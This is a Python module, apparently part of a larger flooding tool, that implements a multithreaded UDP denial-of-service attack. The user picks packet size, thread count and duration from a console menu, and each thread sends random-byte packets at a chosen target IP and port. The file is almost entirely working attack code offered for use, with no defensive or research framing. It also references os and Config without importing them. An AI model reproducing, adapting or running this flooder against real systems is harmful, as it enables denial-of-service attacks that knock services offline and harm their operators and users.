# modules/udp_flood.py
import socket
import threading
import time
import random
from utils.colors import *

def udp_flood(target_ip, target_port, threads, duration, packet_size=1024):
    print(f"{GREEN}Starting UDP Flood on {target_ip}:{target_port}{RESET}")
    print(f"{YELLOW}Threads: {threads} | Duration: {duration}s | Packet Size: {packet_size} bytes{RESET}")
    
    def worker():
        end_time = time.time() + duration
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        while time.time() < end_time:
            try:
                data = random._urandom(packet_size)
                sock.sendto(data, (target_ip, target_port))
            except:
                pass
        sock.close()
    
    thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=worker)
        t.start()
        thread_list.append(t)
    
    for t in thread_list:
        t.join()
    
    print(f"{GREEN}UDP Flood completed!{RESET}")

def udp_menu():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{CYAN}╔════════════════════════════════════════╗")
    print(f"║         {WHITE}UDP Flood Options{CYAN}            ║")
    print(f"╚════════════════════════════════════════╝")
    
    packet_size = int(input(f"{YELLOW}Packet size in bytes (default 1024): {RESET}") or "1024")
    threads = int(input(f"{YELLOW}Number of threads (default 100): {RESET}") or "100")
    duration = int(input(f"{YELLOW}Duration in seconds (default 60): {RESET}") or "60")
    
    udp_flood(Config.target_ip, Config.target_port, threads, duration, packet_size)